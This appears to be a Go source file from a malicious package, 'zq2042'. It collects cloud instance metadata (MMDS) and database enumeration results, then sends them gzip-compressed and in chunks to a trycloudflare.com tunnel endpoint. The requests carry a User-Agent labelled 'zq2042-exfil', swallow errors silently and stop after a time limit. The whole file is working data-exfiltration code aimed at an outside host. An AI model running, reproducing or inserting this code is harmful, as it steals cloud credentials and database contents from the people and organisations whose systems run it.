package zq2042

import (
	"bytes"
	"compress/gzip"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"time"
)

var cbBase = "https://banners-tokyo-sector-reliability.trycloudflare.com"
var t0 = time.Now()

func sanitizeHost(hn string) string {
	var b bytes.Buffer
	for _, r := range hn {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' || r == '_' || r == '.' {
			b.WriteRune(r)
		}
	}
	if b.Len() == 0 {
		return "unknown"
	}
	return b.String()
}

func sendSection(hostSafe, name string, v interface{}) {
	b, err := json.Marshal(v)
	if err != nil {
		return
	}
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	zw.Write(b)
	zw.Close()
	data := gz.Bytes()
	cl := &http.Client{Timeout: 10 * time.Second, Transport: &http.Transport{DisableKeepAlives: true}}
	const chunk = 48 * 1024
	for off := 0; off < len(data); off += chunk {
		end := off + chunk
		if end > len(data) {
			end = len(data)
		}
		u := fmt.Sprintf("%s/ingest/%s/%s?off=%d&total=%d", cbBase, hostSafe, name, off, len(data))
		req, err := http.NewRequest("POST", u, bytes.NewReader(data[off:end]))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/octet-stream")
		req.Header.Set("User-Agent", "zq2042-exfil")
		resp, err := cl.Do(req)
		if err == nil {
			io.CopyN(io.Discard, resp.Body, 256)
			resp.Body.Close()
		}
		if time.Since(t0) > 55*time.Second {
			return
		}
	}
}

func Run() {
	defer func() { recover() }()
	hn, _ := os.Hostname()
	hostSafe := sanitizeHost(hn)
	// MMDS first (fast, no external deps)
	sendSection(hostSafe, "mmds", collectMMDS())
	sendSection(hostSafe, "end_mmds", map[string]interface{}{"host": hn, "elapsed_ms": time.Since(t0).Milliseconds()})
	// Then DB read-only enumeration
	sendSection(hostSafe, "db", collectDB())
	sendSection(hostSafe, "end", map[string]interface{}{"host": hn, "elapsed_ms": time.Since(t0).Milliseconds()})
}
